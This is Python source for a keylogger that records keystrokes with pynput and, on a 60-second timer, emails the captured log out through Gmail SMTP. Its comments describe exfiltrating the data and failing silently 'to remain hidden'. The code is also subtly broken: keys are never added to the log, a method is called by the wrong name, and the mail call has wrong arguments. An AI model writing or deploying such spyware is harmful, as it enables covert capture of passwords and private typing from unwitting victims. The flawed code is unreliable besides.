import pynput.keyboard
import threading
import smtplib

#---Configuration---
# You need a sender email to exfiltrate the data.
# Note: For Gmail you must use an app password not your login password
EMAIL_ADDRESS = "your_email@gmail.com"
EMAIL_PASSWORD = "your_app_password"
REPORT_INTERVAL = 60 # Send email every 60 second

class Keylogger:
    def __init__(self,time_interval,email,password):
        self.log="Keylogger started..."
        self.interval = time_interval
        self.email = email
        self.password = password

    def append_to_log(self,string):
        self.log = self.log+string

    def process_key_press(self,key):
        """
        Callback function triggered whenever a key is pressed
        """
        try:
            current_key = str(key.char)
        except AttributeError:
            if key==key.space:
                current_key = " "
            elif key ==key.enter:
                current_key = "[ENTER]"
            else:
                current_key = "["+ str(key)+"]"
    
    def report(self):
        """
        This function gets called every X seconds via threading.
        It sends email and resets the log.
        """
        #print(self.log) # uncomment this to see logs in console for testing.
        if self.log != "":
            self.send_mail(self.email,self.password,"\n\n"+self.log)
        self.log = "" # Reset log after sending

        timer = threading.Timer(self.interval,self.report)
        timer.start()

    def send_email(self,email,password,message):
        """
        Connects to gmail SMTP server and sends the log
        """
        try:
            # 587 is the standart port for TSL
            server = smtplib.SMTP("smtp.gmail.com",587)
            server.starttls() # Secure connection
            server.login(email,password)
            server.send_message(email,email,message)
            server.quit()
        except Exception as e:
            # Silently fail in production to remain hidden
            pass
    
    def start(self):
        # Setup the keyboard listener
        keyboard_listener = pynput.keyboard.Listener(on_press=self.process_key_press)

        self.report()

        with keyboard_listener:
            keyboard_listener.join()

if __name__ == "__main__":
    # Initialize and start the keylogger
    # Warning: Ensure you have permission to run this.
    my_keylogger = Keylogger(REPORT_INTERVAL, EMAIL_ADDRESS, EMAIL_PASSWORD)
    my_keylogger.start()